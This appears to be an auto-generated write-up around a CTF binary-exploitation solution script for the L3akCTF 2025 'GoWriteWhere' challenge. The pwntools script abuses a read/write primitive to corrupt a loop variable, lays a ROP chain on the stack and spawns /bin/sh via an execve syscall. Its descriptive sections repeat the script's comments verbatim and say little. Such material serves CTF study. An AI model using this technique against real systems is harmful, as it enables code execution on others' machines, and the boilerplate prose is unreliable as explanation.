# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-86E7161864AADEC5`
> Repository: L3AK-TEAM/L3akCTF-2025-public
> Original path: pwn/GoWriteWhere/solution/solve.py
> Source: https://github.com/L3AK-TEAM/L3akCTF-2025-public/blob/74f9e7c5868af009e76839ef874aa7746c4d145d/pwn/GoWriteWhere/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** L 3 AkCTF 2025 Public
**Difficulty:** 

## Description

might need to adjust this, uncomment the previous lines to leak the usual stack address write to the variable i in the for loop adjust this too

## Concept

might need to adjust this, uncomment the previous lines to leak the usual stack address write to the variable i in the for loop adjust this too

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

might need to adjust this, uncomment the previous lines to leak the usual stack address write to the variable i in the for loop adjust this too

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
from pwn import *

r = remote('localhost', 5000)
context.binary = exe = ELF('./chall')

def read(addr):
    r.sendline(b'r')
    r.sendline(hex(addr))
    r.recvuntil(hex(addr).encode() + b': ')
    return int(r.recvline(keepends=False), 16)

def write(addr, byte):
    r.sendline(b'w')
    r.sendline(hex(addr))
    r.sendline(hex(byte))
    return r.clean()

"""print(hex(read(0xc0000061c2)))
exit()"""
# might need to adjust this, uncomment the previous lines to leak the usual stack address
f_addr = 0xc00010cdb8
print(hex(f_addr))

# write to the variable i in the for loop
print(write(f_addr + 1, 0xff))

# adjust this too
ret_addr = 0xc00010cf48

rop = ROP(exe)
rop.raw(0x46b3e6)
rop.raw(0)
rop.raw(0x4224c4)
rop.raw(exe.bss(0x300))
rop.raw(0x41338f)
rop.raw(0x4224c4)
rop.raw(0)
rop.raw(0x46e7c6)
rop.raw(rop.find_gadget(['syscall', 'ret']))

rop.raw(0x46b3e6)
rop.raw(exe.bss(0x300))
rop.raw(0x4224c4)
rop.raw(0)
rop.raw(0x41338f)
rop.raw(0x412ac3)
rop.raw(0)
rop.raw(0x404846)
rop.raw(0x4224c4)
rop.raw(0x3b)
rop.raw(rop.find_gadget(['syscall', 'ret']))

chain = rop.chain()
for ind, i in enumerate(chain):
    write(ret_addr + ind, i)

print(write(f_addr + 1, 0))
print(write(f_addr, 0))

r.sendline(b'/bin/sh\0')

r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `L3AK-TEAM/L3akCTF-2025-public`
- Path: `pwn/GoWriteWhere/solution/solve.py`
- Commit: `74f9e7c5868af009e76839ef874aa7746c4d145d`
- URL: https://github.com/L3AK-TEAM/L3akCTF-2025-public/blob/74f9e7c5868af009e76839ef874aa7746c4d145d/pwn/GoWriteWhere/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
